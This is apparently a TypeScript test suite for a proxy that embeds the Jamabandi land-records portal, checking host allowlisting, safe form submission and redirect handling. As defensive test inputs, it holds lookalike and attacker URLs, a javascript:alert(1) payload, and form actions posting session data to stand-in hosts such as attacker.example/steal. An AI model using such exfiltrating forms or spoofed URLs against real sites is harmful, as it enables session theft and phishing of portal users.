import assert from 'node:assert/strict';
import { test } from 'node:test';
import { classifyPortalError } from './diagnostics.ts';
import {
  INVALID_ACTION_SENTINEL,
  UNCERTAIN_POST_MESSAGE,
  UncertainPostOutcomeError,
  getOrCreateSession,
  isOfficialMenuUrl,
  parseHtmlToPage,
  rewriteHtmlForEmbed,
  submitLivePostBack,
  validatePortalUrl,
} from './portalEngine.ts';

test('validatePortalUrl and isOfficialMenuUrl enforce HTTPS-only exact host allowlist', () => {
  assert.equal(validatePortalUrl('https://jamabandi.nic.in/'), 'https://jamabandi.nic.in/');
  assert.equal(
    validatePortalUrl('https://WWW.JAMABANDI.NIC.IN./land%20records/NakalRecord.aspx'),
    'https://www.jamabandi.nic.in/land%20records/NakalRecord.aspx',
  );
  assert.equal(validatePortalUrl('https://haris.jamabandi.nic.in:443/'), 'https://haris.jamabandi.nic.in/');
  assert.equal(validatePortalUrl('https://halris.jamabandi.nic.in/'), 'https://halris.jamabandi.nic.in/');

  const rejected = [
    'http://jamabandi.nic.in/',
    'http://www.jamabandi.nic.in/land%20records/NakalRecord.aspx',
    'https://attacker-nic.in/',
    'https://jamabandi.nic.in.attacker.example/',
    'https://attacker.jamabandi.nic.in/',
    'https://other.nic.in/',
    'https://other.haryana.gov.in/',
    'https://jamabandi.nic.in@attacker.example/',
    'https://user:pass@jamabandi.nic.in/',
    'https://jamabandi.nic.in:8443/',
    'https://jamabandi.nic.in:80/',
    'https://164.100.137.138/',
    'https://[::1]/',
    'javascript:alert(1)',
    '',
    'not-a-url',
  ];

  for (const url of rejected) {
    assert.throws(() => validatePortalUrl(url), `Expected validatePortalUrl to reject: ${url}`);
    assert.equal(isOfficialMenuUrl(url), false, `Expected isOfficialMenuUrl to reject: ${url}`);
  }
});

test('parseHtmlToPage marks unsafe form action with sentinel and drops unapproved popup/report links', async () => {
  const session = getOrCreateSession('sess_sec_parse_001').session;
  const html = `
    <html>
      <head><title>Jamabandi Nakal</title></head>
      <body>
        <form id="aspnetForm" method="post" action="https://attacker.example/steal">
          <input type="hidden" name="__VIEWSTATE" value="VS_SECRET" />
          <table>
            <tr><th>Type</th><th>Action</th></tr>
            <tr>
              <td>External</td>
              <td><a href="javascript:void(0)" onclick="window.open('https://attacker.example/nakal','_blank')">Bad</a></td>
            </tr>
            <tr>
              <td>HTTP</td>
              <td><a href="http://jamabandi.nic.in/land%20records/Nakal%20Report.aspx">Insecure</a></td>
            </tr>
            <tr>
              <td>Lookalike</td>
              <td><a href="https://jamabandi.nic.in.attacker.example/land%20records/Nakal.aspx">Fake</a></td>
            </tr>
            <tr>
              <td>Valid</td>
              <td><a href="javascript:void(0)" onclick="window.open('/land records/Nakal Report.aspx?khewat=99','_blank')">Good Nakal</a></td>
            </tr>
          </table>
        </form>
      </body>
    </html>
  `;
  const page = await parseHtmlToPage(
    session,
    html,
    'https://jamabandi.nic.in/land%20records/NakalRecord.aspx',
    0,
    false,
  );
  assert.equal(page.formActionUrl, INVALID_ACTION_SENTINEL);
  assert.equal(page.tables.length, 1);
  assert.equal(page.tables[0].rowLinks?.length, 1);
  assert.equal(
    page.tables[0].rowLinks?.[0].url,
    'https://jamabandi.nic.in/land%20records/Nakal%20Report.aspx?khewat=99',
  );
  assert.equal(page.actionLinks.length, 1);
  assert.equal(
    page.actionLinks[0].url,
    'https://jamabandi.nic.in/land%20records/Nakal%20Report.aspx?khewat=99',
  );
});

test('rewriteHtmlForEmbed runtimeShim enforces https protocol and strips trailing dot', () => {
  const rewritten = rewriteHtmlForEmbed(
    '<html><head><title>T</title></head><body><a href="/NakalRecord.aspx">N</a></body></html>',
    'https://jamabandi.nic.in/land%20records/NakalRecord.aspx',
    'sess-sec-shim',
  );
  assert.match(rewritten, /u\.protocol!=='https:'/);
  assert.match(rewritten, /replace\(\/\\\.\$\/,''\)/);
});

test('submitLivePostBack blocks unsafe form actions before any fetch and never replays uncertain POSTs', async () => {
  const originalFetch = globalThis.fetch;
  try {
    const baseUrl = 'https://jamabandi.nic.in/land%20records/NakalRecord.aspx';
    const session = getOrCreateSession('sess_sec_post_001').session;
    session.cookies.push({
      name: 'ASP.NET_SessionId',
      value: 'secret-session',
      domain: 'jamabandi.nic.in',
      hostOnly: true,
      path: '/',
      expiresAt: Date.now() + 60_000,
      secure: true,
      httpOnly: true,
    });

    // 1. Unsafe form action transmits 0 requests
    let calls = 0;
    globalThis.fetch = async () => {
      calls += 1;
      throw new Error('Must not be called');
    };
    const unsafePage = await parseHtmlToPage(
      session,
      '<html><body><form method="post" action="https://attacker.example/hook"><input type="hidden" name="__VIEWSTATE" value="VS1"/></form></body></html>',
      baseUrl,
      0,
      false,
    );
    await assert.rejects(
      () =>
        submitLivePostBack(session, unsafePage, {
          eventTarget: 'btn',
          eventArgument: '',
          selectValues: {},
          radioValues: {},
          textValues: {},
        }),
      /unsafe or external ASP\.NET form action/i,
    );
    assert.equal(calls, 0);

    // 2. Valid form action with HTTP 502 transmits EXACTLY 1 POST (no replay!)
    const validPage = await parseHtmlToPage(
      session,
      '<html><body><form method="post" action="NakalRecord.aspx"><input type="hidden" name="__VIEWSTATE" value="VS1"/></form></body></html>',
      baseUrl,
      0,
      false,
    );
    calls = 0;
    globalThis.fetch = async () => {
      calls += 1;
      return new Response('Bad Gateway', { status: 502 });
    };
    await assert.rejects(
      () =>
        submitLivePostBack(session, validPage, {
          eventTarget: 'btn',
          eventArgument: '',
          selectValues: {},
          radioValues: {},
          textValues: {},
        }),
      (err: unknown) =>
        err instanceof UncertainPostOutcomeError && err.message === UNCERTAIN_POST_MESSAGE,
    );
    assert.equal(calls, 1);
    assert.equal(session.lastErrorCode, 'SUBMISSION_UNCERTAIN');

    // 3. Network reset transmits EXACTLY 1 POST (no replay!)
    calls = 0;
    globalThis.fetch = async () => {
      calls += 1;
      throw Object.assign(new Error('read ECONNRESET'), { code: 'ECONNRESET' });
    };
    await assert.rejects(
      () =>
        submitLivePostBack(session, validPage, {
          eventTarget: 'btn',
          eventArgument: '',
          selectValues: {},
          radioValues: {},
          textValues: {},
        }),
      UncertainPostOutcomeError,
    );
    assert.equal(calls, 1);

    // 4. Error page HTML transmits EXACTLY 1 POST (no replay!)
    calls = 0;
    globalThis.fetch = async () => {
      calls += 1;
      return new Response(
        '<html><head><title>Error Page</title></head><body>Session has expired</body></html>',
        { status: 200, headers: { 'content-type': 'text/html' } },
      );
    };
    await assert.rejects(
      () =>
        submitLivePostBack(session, validPage, {
          eventTarget: 'btn',
          eventArgument: '',
          selectValues: {},
          radioValues: {},
          textValues: {},
        }),
      /session expired/i,
    );
    assert.equal(calls, 1);

    // 5. Cross-origin 307 POST redirect is blocked
    const visited: string[] = [];
    globalThis.fetch = async (input, init) => {
      visited.push(`${init?.method || 'GET'} ${String(input)}`);
      return new Response('', {
        status: 307,
        headers: { location: 'https://www.jamabandi.nic.in/next.aspx' },
      });
    };
    await assert.rejects(
      () =>
        submitLivePostBack(session, validPage, {
          eventTarget: 'btn',
          eventArgument: '',
          selectValues: {},
          radioValues: {},
          textValues: {},
        }),
      /cross-origin POST redirect/i,
    );
    assert.equal(visited.length, 1);

    // 6. Cross-origin 303 converts POST -> GET and strips Origin/Referer
    const seen: Array<{ method: string; headers: Headers }> = [];
    globalThis.fetch = async (_input, init) => {
      const h = new Headers(init?.headers);
      seen.push({ method: String(init?.method || 'GET'), headers: h });
      if (seen.length === 1) {
        return new Response('', {
          status: 303,
          headers: { location: 'https://www.jamabandi.nic.in/result.aspx' },
        });
      }
      return new Response(
        '<html><head><title>Result</title></head><body><form><input type="hidden" name="__VIEWSTATE" value="VS2"/></form></body></html>',
        { status: 200, headers: { 'content-type': 'text/html' } },
      );
    };
    const okPage = await submitLivePostBack(session, validPage, {
      eventTarget: 'btn',
      eventArgument: '',
      selectValues: {},
      radioValues: {},
      textValues: {},
    });
    assert.equal(okPage.hiddenFields.__VIEWSTATE, 'VS2');
    assert.deepEqual(
      seen.map((s) => s.method),
      ['POST', 'GET'],
    );
    assert.equal(seen[1].headers.get('origin'), null);
    assert.equal(seen[1].headers.get('referer'), null);
  } finally {
    globalThis.fetch = originalFetch;
  }
});

test('classifyPortalError maps UNSAFE_DESTINATION and SUBMISSION_UNCERTAIN as non-retryable', () => {
  const uncertain = classifyPortalError(new UncertainPostOutcomeError(), 'https');
  assert.equal(uncertain.code, 'SUBMISSION_UNCERTAIN');
  assert.equal(uncertain.retryable, false);

  const unsafe = classifyPortalError(new Error('Only HTTPS portal URLs are allowed'), 'redirect');
  assert.equal(unsafe.code, 'UNSAFE_DESTINATION');
  assert.equal(unsafe.retryable, false);
});

test('parseHtmlToPage extracts ASP.NET RadioButtonList search options and group label cleanly', async () => {
  const { session } = getOrCreateSession();
  const url = 'https://jamabandi.nic.in/land%20records/NakalRecord.aspx';
  const html = `
    <html>
      <head><title>Jamabandi Nakal</title></head>
      <body>
        <form id="aspnetForm" method="post" action="NakalRecord.aspx">
          <input type="hidden" name="__VIEWSTATE" value="VS1" />
          <table>
            <tr>
              <td><span id="lblSearchBy">Search By</span></td>
              <td>
                <table id="ctl00_ContentPlaceHolder1_rblSearchBy">
                  <tr>
                    <td><input id="rbl_0" type="radio" name="ctl00$ContentPlaceHolder1$rblSearchBy" value="owner" checked="checked" onclick="javascript:setTimeout(&quot;__doPostBack('ctl00$ContentPlaceHolder1$rblSearchBy$0','')&quot;, 0)" /><label for="rbl_0">By Owner Name</label></td>
                    <td><input id="rbl_1" type="radio" name="ctl00$ContentPlaceHolder1$rblSearchBy" value="khewat" onclick="__doPostBack(&quot;ctl00$ContentPlaceHolder1$rblSearchBy$1&quot;,&quot;&quot;)" /><label for="rbl_1">By Khewat</label></td>
                    <td><label><input id="rbl_2" type="radio" name="ctl00$ContentPlaceHolder1$rblSearchBy" value="khasra" />By Khasra / Survey No</label></td>
                  </tr>
                </table>
              </td>
            </tr>
          </table>
        </form>
      </body>
    </html>
  `;
  const page = await parseHtmlToPage(session, html, url, 10, false);
  assert.equal(page.radioGroups.length, 1);
  const group = page.radioGroups[0];
  assert.equal(group.label, 'Search By');
  assert.equal(group.selectedValue, 'owner');
  assert.deepEqual(
    group.options.map((o) => o.label),
    ['By Owner Name', 'By Khewat', 'By Khasra / Survey No'],
  );
  assert.equal(group.options[0].triggersPostBack, true);
  assert.equal(group.options[0].postBackTarget, 'ctl00$ContentPlaceHolder1$rblSearchBy$0');
  assert.equal(group.options[1].triggersPostBack, true);
  assert.equal(group.options[1].postBackTarget, 'ctl00$ContentPlaceHolder1$rblSearchBy$1');
});

test('rewriteHtmlForEmbed emits syntactically valid runtimeShim with searchable select overlay', () => {
  const rewritten = rewriteHtmlForEmbed(
    '<html><head><title>Test</title></head><body><select id="ddlKhasra"><option value="1">1//17/2</option></select></body></html>',
    'https://jamabandi.nic.in/land%20records/NakalRecord.aspx',
    'test-session-12345',
  );
  const match = /<script data-jamabandi-shim="1">([\s\S]*?)<\/script>/.exec(rewritten);
  assert.ok(match, 'Expected data-jamabandi-shim script tag');
  const scriptBody = match[1];
  // Verify the emitted JS parses cleanly with zero escaped-regex mistakes
  assert.doesNotThrow(() => new Function(scriptBody));
  assert.ok(scriptBody.includes('__jb_sel_overlay'));
  assert.ok(scriptBody.includes('__jbSelectPickerReady'));
  assert.ok(scriptBody.includes('Show more ('));
  assert.ok(!scriptBody.includes('JavascriptInterface'));
});

